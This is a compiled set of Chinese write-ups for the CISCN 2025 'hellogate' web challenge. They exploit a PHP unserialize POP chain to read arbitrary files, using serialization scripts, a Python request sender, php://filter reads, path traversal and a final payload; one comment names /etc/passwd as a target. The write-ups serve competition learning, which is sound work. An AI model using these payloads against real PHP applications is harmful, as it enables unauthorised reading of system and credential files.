---
赛事: 第十九届全国大学生信息安全竞赛（创新实践能力赛）暨第三届“长城杯”网数智安全大赛（防护赛）
年份: 2025
阶段: 初赛（2025-12-28 线上）
题目: hellogate
方向: Web安全
来源: c1oudfl0w0.github.io https://c1oudfl0w0.github.io/blog/2025/12/28/CISCN-CCB2025/；luoy.ing（落樱） https://luoy.ing/posts/ciscn-s19-quals-writeup/；blog.moling.ink（墨凌） https://blog.moling.ink/articles/2025-ccb-ciscn/；chuzoux.top https://chuzoux.top/posts/2025-ccb-ciscn-quals/；cnblogs / Havoc https://www.cnblogs.com/Havoc/articles/19422254
抓取时间: 2026-12-13
完整度: 完整
---

# hellogate Web安全 Writeup

## 题面

> 无描述

## 公开题解

### 来源：c1oudfl0w0.github.io

> 原文：https://c1oudfl0w0.github.io/blog/2025/12/28/CISCN-CCB2025/

# hellogate

进去一张图，抓包一看源码藏在响应体底下

```php
<?
error_reporting(0);
class A {
    public $handle;
    public function triggerMethod() {
        echo "" . $this->handle;
    }
}
class B {
    public $worker;
    public $cmd;
    public function __toString() {
        return $this->worker->result;
    }
}
class C {
    public $cmd;
    public function __get($name) {
        echo file_get_contents($this->cmd);
    }
}
$raw = isset($_POST['data']) ? $_POST['data'] : '';
header('Content-Type: image/jpeg');
readfile("muzujijiji.jpg");
highlight_file(__FILE__);
$obj = unserialize($_POST['data']);
$obj->triggerMethod();
```

exp：

```php
<?php
class A {
    public $handle;
}
class B {
    public $worker;
    public $cmd="/flag";
}
class C {
    public $cmd;
}
$a = new B();
$a->worker = new A();
echo serialize($a);
```

---

### 来源：luoy.ing（落樱）

> 原文：https://luoy.ing/posts/ciscn-s19-quals-writeup/

## [Web 安全] hellogate

很简单的反序列化，但是先塞个图片给我干啥呢。

```
class A { public $handle; }
class B { public $worker; public $cmd; }
class C { public $cmd; }

$c = new C();
$c->cmd = '/flag';
$b = new B();
$b->worker = $c;
$a = new A();
$a->handle = $b;

file_put_contents('payload.txt', serialize($a));
```

```
import requests

TARGET = "https://[REDACTED]/"

with open('payload.txt', 'rb') as f:
    payload = f.read()

body = {"data": payload}

response = requests.post(TARGET, data=body)
response.raise_for_status()

end_of_jpg = response.content.find(b"\xff\xd9") + 2
data = response.content[end_of_jpg:]

with open("response.html", "wb") as f:
    f.write(data)

print(data[data.rfind(b">")+1:].decode())
```

### 来源：blog.moling.ink（墨凌）

> 原文：https://blog.moling.ink/articles/2025-ccb-ciscn/

### Hellogate

默认网页抓包，在最下面发现网页源码

![image](https://blog.moling.ink/articles/2025-ccb-ciscn/2025-ccb-ciscn_00.png)

构造pop链 A->B->C 尝试查看index.php内容

 ```php <?php class A {     public $handle;     public function triggerMethod() {         echo "" . $this->handle;     } } class B {     public $worker;     public function __toString() {         return $this->worker->result;     } } class C {  public $cmd;     public function __get($name) {         echo file_get_contents($this->cmd);     }  }    $c = new C();  $c->cmd = "php://filter/read=convert.base64-encode/resource=index.php";  $b = new B();  $b->worker = $c;  $a = new A();  $a->handle = $b;  $d = serialize($a);  echo $d;  ?> ``` |

没有发现任何线索，直接读取flag文件

 ```php <?php class A {     public $handle;     public function triggerMethod() {         echo "" . $this->handle;     } } class B {     public $worker;     public function __toString() {         return $this->worker->result;     } } class C {     public $cmd;     public function __get($name) {         echo file_get_contents($this->cmd);     } }   $c = new C(); $c->cmd = "php://filter/read=convert.base64-encode/resource=/flag"; $b = new B(); $b->worker = $c; $a = new A(); $a->handle = $b; $d = serialize($a); echo $d; ?> ``` |

解base64

![image](https://blog.moling.ink/articles/2025-ccb-ciscn/2025-ccb-ciscn_01.png)

### 来源：chuzoux.top

> 原文：https://chuzoux.top/posts/2025-ccb-ciscn-quals/

### hellogate | 1187[#](#hellogate--1187)

#### 第一步：使用burp suite直接访问[#](#第一步使用burp-suite直接访问)

我们查看到数据包内的最后含有php代码片段
（其实将图片下载下来 然后用010 editor打开也能看到）

```
1<?php2error_reporting(0);3class A {4    public $handle;5    public function triggerMethod() {6        echo "" . $this->handle;7    }8}9class B {10    public $worker;11    public $cmd;12    public function __toString() {13        return $this->worker->result;14    }15}16class C {17    public $cmd;18    public function __get($name) {19        echo file_get_contents($this->cmd);20    }21}22$raw = isset($_POST['data']) ? $_POST['data'] : '';23header('Content-Type: image/jpeg');24readfile("muzujijiji.jpg");25highlight_file(__FILE__);26$obj = unserialize($_POST['data']);27$obj->triggerMethod();
```

#### 第二步：分析代码漏洞[#](#第二步分析代码漏洞)

一个简单的php反序列化漏洞+文件包含漏洞

我们最后的目的是file\_get\_contents

于是反推链子 C::\_\_get（C::file\_get\_contents） -> B::\_\_toString -> A::triggerMethod

编写 payload

```
1<?php2
3error_reporting(0);4
5class A {6    public $handle;7    public function triggerMethod() {8        echo "" . $this->handle;9    }10}11
12class B {13    public $worker;14    public $cmd;15    public function __toString() {16        return $this->worker->result;17    }18}19class C {20    public $cmd;21    public function __get($name) {22        echo file_get_contents($this->cmd);23    }24}25
26// $raw = isset($_POST['data']) ? $_POST['data'] : '';27// header('Content-Type: image/jpeg');28// readfile("muzujijiji.jpg");29// highlight_file(__FILE__);30
31$a = new A;32$a ->handle=new B;33$a ->handle->worker=new C;34$a ->handle->worker->cmd = "{文件包含}";35echo urlencode(serialize($a));36
37//$obj = $a;38//$obj->triggerMethod();
```

我们就可以调用file\_get\_contents();函数了

同时利用文件包含漏洞进行测试
cmd=“php://filter/read=convert.base64-encode/resource=index.php”

在得到的数据包末尾发现base64数据

```
1PD9waHAKZXJyb3JfcmVwb3J0aW5nKDApOwpjbGFzcyBBIHsKICAgIHB1YmxpYyAkaGFuZGxlOwogICAgcHVibGljIGZ1bmN0aW9uIHRyaWdnZXJNZXRob2QoKSB7CiAgICAgICAgZWNobyAiIiAuICR0aGlzLT5oYW5kbGU7IAogICAgfQp9CmNsYXNzIEIgewogICAgcHVibGljICR3b3JrZXI7CiAgICBwdWJsaWMgJGNtZDsKICAgIHB1YmxpYyBmdW5jdGlvbiBfX3RvU3RyaW5nKCkgewogICAgICAgIHJldHVybiAkdGhpcy0+d29ya2VyLT5yZXN1bHQ7CiAgICB9Cn0KY2xhc3MgQyB7CiAgICBwdWJsaWMgJGNtZDsKICAgIHB1YmxpYyBmdW5jdGlvbiBfX2dldCgkbmFtZSkgewogICAgICAgIGVjaG8gZmlsZV9nZXRfY29udGVudHMoJHRoaXMtPmNtZCk7CiAgICB9Cn0KJHJhdyA9IGlzc2V0KCRfUE9TVFsnZGF0YSddKSA/ICRfUE9TVFsnZGF0YSddIDogJyc7CmhlYWRlcignQ29udGVudC1UeXBlOiBpbWFnZS9qcGVnJyk7CnJlYWRmaWxlKCJtdXp1amlqaWppLmpwZyIpOwpoaWdobGlnaHRfZmlsZShfX0ZJTEVfXyk7CiRvYmogPSB1bnNlcmlhbGl6ZSgkX1BPU1RbJ2RhdGEnXSk7CiRvYmotPnRyaWdnZXJNZXRob2QoKTs=
```

解码

```
1<?php2error_reporting(0);3class A {4    public $handle;5    public function triggerMethod() {6        echo "" . $this->handle;7    }8}9class B {10    public $worker;11    public $cmd;12    public function __toString() {13        return $this->worker->result;14    }15}16class C {17    public $cmd;18    public function __get($name) {19        echo file_get_contents($this->cmd);20    }21}22$raw = isset($_POST['data']) ? $_POST['data'] : '';23header('Content-Type: image/jpeg');24readfile("muzujijiji.jpg");25highlight_file(__FILE__);26$obj = unserialize($_POST['data']);27$obj->triggerMethod();
```

可得存在此漏洞

#### 第三步：猜测读取flag文件[#](#第三步猜测读取flag文件)

通过反序列化和文件包含漏洞
我们尝试读取flag

对flag.php尝试 ——>无数据返回
对/flag尝试 ——>无数据返回

尝试路径穿越

对../flag尝试 ——> 无数据返回
对../../flag尝试 ——> 无数据返回
对../../../flag尝试 ——>返回base64数据 数据如下

```
1ZmxhZ3szMWI5ZjQ4MS0yMmMzLTQzMjYtYjM3NS1jMGRiYmY2Nzc5N2N9
```

解码得到flag

```
1flag{31b9f481-22c3-4326-b375-c0dbbf67797c}
```

### 来源：cnblogs / Havoc

> 原文：https://www.cnblogs.com/Havoc/articles/19422254

## *hellogate*

可以抓包也可以下载图片，发现图片最下端有`php`代码

```
<?php
error_reporting(0);
class A {
    public $handle;
    public function triggerMethod() {
        echo "" . $this->handle;
    }
}
class B {
    public $worker;
    public $cmd;
    public function __toString() {
        return $this->worker->result;
    }
}
class C {
    public $cmd;
    public function __get($name) {
        echo file_get_contents($this->cmd);
    }
}
$raw = isset($_POST['data']) ? $_POST['data'] : '';
header('Content-Type: image/jpeg');
readfile("muzujijiji.jpg");
highlight_file(__FILE__);
$obj = unserialize($_POST['data']);
$obj->triggerMethod();
```

发现是php反序列化

```
<?php
class A {
    public $handle;
}

class B {
    public $worker;
    public $cmd;
}

class C {
    public $cmd;
}

// 要读取的文件路径
$file_to_read = "/flag";          // 示例：/flag、flag.php、/etc/passwd 等

// 构造对象链
$c = new C();
$c->cmd = $file_to_read;

$b = new B();
$b->worker = $c;

$a = new A();
$a->handle = $b;

$payload = serialize($a);

echo $payload . "\n";
?>
#O:1:"A":1:{s:6:"handle";O:1:"B":2:{s:6:"worker";O:1:"C":1:{s:3:"cmd";s:5:"/flag";}s:3:"cmd";s:0:"";}}
```

最终payload

```
data=O:1:"A":1:{s:6:"handle";O:1:"B":2:{s:6:"worker";O:1:"C":1:{s:3:"cmd";s:5:"/flag";}s:3:"cmd";s:0:"";}}
```

post请求提交，即可获得flag
![image](https://img2024.cnblogs.com/blog/3742966/202601/3742966-20260106175053383-665569195.png)

